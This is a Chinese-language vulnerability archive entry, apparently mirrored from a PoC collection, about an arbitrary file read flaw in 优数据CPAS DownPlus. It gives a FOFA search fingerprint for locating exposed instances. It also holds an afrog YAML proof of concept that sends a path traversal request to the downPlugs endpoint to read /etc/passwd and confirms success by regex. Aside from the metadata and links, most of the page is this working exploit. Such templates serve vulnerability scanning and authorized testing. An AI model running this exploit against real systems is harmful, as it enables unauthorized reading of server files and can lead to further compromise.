---
title: 'youshuju-cpas-downplus-fileread: 优数据CPAS DownPlus文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 优数据CPAS DownPlus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youshuju-cpas-downplus-fileread.yaml
biupoc_url: https://poc.biu.life/ti/_NDw0EdaW3yXUTtxcfbC_ZKceOe5t2WfvOOAi8_qVJas0j6ghFsgK7Ul7uRqxgpM4vxTpq5dZmtYe_KI6ku7F-rIIw0wGsNBxfkbFocS_h11m32SbukLBEbEGimJraYEpmA
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8C%97%E4%BA%AC%E5%8F%8B%E6%95%B0%E8%81%9A%E7%A7%91%E6%8A%80/CPAS%E5%AE%A1%E8%AE%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3594975.html
- https://blog.csdn.net/xc_214/article/details/144734176
- https://cn-sec.com/archives/3675756.html
- https://s4e.io/tools/cpas-management-system-arbitrary-file-read
- https://download.csdn.net/blog/column/12845133/144728265
---

# youshuju-cpas-downplus-fileread: 优数据CPAS DownPlus文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_NDw0EdaW3yXUTtxcfbC_ZKceOe5t2WfvOOAi8_qVJas0j6ghFsgK7Ul7uRqxgpM4vxTpq5dZmtYe_KI6ku7F-rIIw0wGsNBxfkbFocS_h11m32SbukLBEbEGimJraYEpmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：优数据CPAS DownPlus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

优数据CPAS DownPlus文件读取漏洞，可以读取任意文件内容。fofa: body="/cpasm4/static/cap/font/iconfont.css"

## PoC

```yaml
id: youshuju-cpas-downplus-fileread

info:
  name: 优数据CPAS DownPlus文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    优数据CPAS DownPlus文件读取漏洞，可以读取任意文件内容。
    fofa: body="/cpasm4/static/cap/font/iconfont.css"
  reference:
    - https://mp.weixin.qq.com/s/U5fhtRCaoUxj-tay-d_oMw
  tags: youshuju,fileread,lfi
  created: 2024/12/31

rules:
  r0:
    request:
      method: GET
      path: /cpasm4/plugInManController/downPlugs?fileId=../../../../etc/passwd&fileName=1.txt
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_youshuju-cpas-downplus-fileread-优数据cpas-downplus文件读取漏洞.yaml`](../../pocs/2025/2025_youshuju-cpas-downplus-fileread-优数据cpas-downplus文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youshuju-cpas-downplus-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8C%97%E4%BA%AC%E5%8F%8B%E6%95%B0%E8%81%9A%E7%A7%91%E6%8A%80/CPAS%E5%AE%A1%E8%AE%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3594975.html
- https://blog.csdn.net/xc_214/article/details/144734176
- https://cn-sec.com/archives/3675756.html
- https://s4e.io/tools/cpas-management-system-arbitrary-file-read
- https://download.csdn.net/blog/column/12845133/144728265
